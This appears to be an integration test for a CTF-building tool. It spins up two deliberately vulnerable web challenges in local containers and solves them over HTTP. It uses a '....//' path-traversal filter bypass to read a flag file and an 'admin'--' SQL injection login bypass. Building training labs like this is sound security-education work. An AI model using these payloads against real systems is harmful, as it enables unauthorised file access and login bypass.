"""End-to-end test: build a jeopardy CTF, bring it up with a real compose
provider, and solve two challenges over HTTP.

Marked ``integration`` and skipped unless a compose provider is available, so it
runs in CI (Docker) but never blocks the fast unit suite. Run it explicitly with::

    pytest -m integration
"""

from __future__ import annotations

import json
import shutil
import subprocess
import time
import urllib.error
import urllib.request
from pathlib import Path

import pytest
import yaml
from typer.testing import CliRunner

from pwnfoundry.cli import app

runner = CliRunner()

# Candidate compose front-ends, in preference order.
_PROVIDERS = (["docker", "compose"], ["podman", "compose"], ["podman-compose"], ["docker-compose"])


def _find_provider() -> list[str] | None:
    for prov in _PROVIDERS:
        if shutil.which(prov[0]) is None:
            continue
        try:
            r = subprocess.run([*prov, "version"], check=False, capture_output=True, timeout=30)
        except (OSError, subprocess.TimeoutExpired):
            continue
        if r.returncode == 0:
            return prov
    return None


def _get(url: str, *, data: bytes | None = None, timeout: float = 5) -> str:
    with urllib.request.urlopen(url, data=data, timeout=timeout) as resp:
        return resp.read().decode()


def _wait(url: str, attempts: int = 60, delay: float = 2.0) -> None:
    for _ in range(attempts):
        try:
            _get(url)
            return
        except (urllib.error.URLError, ConnectionError, TimeoutError):
            time.sleep(delay)
    raise AssertionError(f"service never came up: {url}")


@pytest.mark.integration
def test_jeopardy_stack_builds_and_solves(tmp_path: Path):
    provider = _find_provider()
    if provider is None:
        pytest.skip("no compose provider (docker compose / podman compose) available")

    cfg = tmp_path / "it.yml"
    cfg.write_text(
        "name: it\ntype: jeopardy\nseed: 2\nbase_port: 18000\nchallenges:\n"
        "  - module: web/lfi-viewer\n  - module: web/sqli-login\n"
    )
    out = tmp_path / "out"
    assert runner.invoke(app, ["build", str(cfg), "-o", str(out)]).exit_code == 0

    solutions = json.loads((out / "solutions.json").read_text())
    lfi_flag = solutions["web/lfi-viewer"]["flag"]
    sqli_flag = solutions["web/sqli-login"]["flag"]

    # host ports, read straight from the generated compose file
    compose = yaml.safe_load((out / "compose.yml").read_text())
    ports = {name: svc["ports"][0].split(":")[0] for name, svc in compose["services"].items()}
    lfi = f"http://127.0.0.1:{ports['web-lfi-viewer']}"
    sqli = f"http://127.0.0.1:{ports['web-sqli-login']}"

    up = subprocess.run([*provider, "up", "-d", "--build"], check=False, cwd=out, capture_output=True,
                        text=True, timeout=600)
    assert up.returncode == 0, up.stderr
    try:
        _wait(lfi + "/")

        # LFI: single-pass "../" filter is bypassed by "....//"
        page = _get(lfi + "/view?page=....//....//....//flag.txt")
        assert lfi_flag in page, "LFI did not leak the flag"

        # SQLi: classic auth bypass
        body = _get(sqli + "/", data=b"username=admin'--&password=x")
        assert sqli_flag in body, "SQLi auth bypass did not return the admin flag"

        # the skin is applied end to end
        assert 'class="brand"' in _get(lfi + "/")
    finally:
        subprocess.run([*provider, "down"], check=False, cwd=out, capture_output=True, timeout=120)
